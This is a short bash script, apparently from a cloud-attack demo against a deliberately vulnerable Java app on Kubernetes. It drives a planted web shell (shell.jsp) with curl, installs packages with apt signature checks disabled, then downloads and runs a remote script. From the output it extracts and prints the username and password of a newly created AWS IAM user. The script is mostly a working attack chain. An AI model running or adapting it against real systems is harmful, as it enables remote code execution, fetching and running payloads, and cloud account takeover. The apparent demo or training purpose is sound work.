#!/usr/bin/env bash

export HOST=$(kubectl get svc app1-java-vuln-app-service -n app1 -o jsonpath='{.status.loadBalancer.ingress[*].hostname}')

echo
echo $HOST
echo


# Apply line endings as neccessary  # ToDo cleanup
find ./ -type f -name "*.env" -exec perl -pi -e 's/\r\n|\n|\r/\n/g' {} \;

# Read environment variables
chmod +x infra/outputs/variables.env
source ./infra/outputs/variables.env

# Helper function to remote execute commands
remote_exec () {
    echo "[+] Executing $2"
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}

OUT=0
#remote_exec OUT "apt update"
#remote_exec OUT "apt install curl unzip less awscli -y"

remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true update"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install curl -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install unzip -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install awscli -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install jq -y"

remote_exec OUT "curl -o panw.sh ${SCRIPT_URL}"
remote_exec OUT "chmod +x panw.sh"
remote_exec OUT "bash panw.sh"

#echo $OUT

# Parse useful fields from OUT (only the first match of each)
USER_NAME=$(echo "$OUT" | grep -oP '"UserName"\s*:\s*"\K[^"]+' | head -n 1)
USER_ID=$(echo "$OUT" | grep -oP '"UserId"\s*:\s*"\K[^"]+' | head -n 1)
PASSWORD=$(echo "$OUT" | grep -oP "Password\s*:\s*'?\K[^']+" | head -n 1)
SIGNIN_URL=$(echo "$OUT" | grep -Poz 'SIGNIN\s+URL\s*:\s*\Khttps://[^\s]+' | tr -d '\0' | head -n 1)

echo
echo -e "\e[1mAWS IAM User Created:\e[0m"
echo -e "  👤 UserName: \e[32m${USER_NAME}\e[0m"
echo -e "  🆔 UserId:   \e[32m${USER_ID}\e[0m"
echo -e "  🔐 Password: \e[31m${PASSWORD}\e[0m"
echo -e "  🔗 Sign-In:  \e[34m${SIGNIN_URL:-[Not found]}\e[0m"
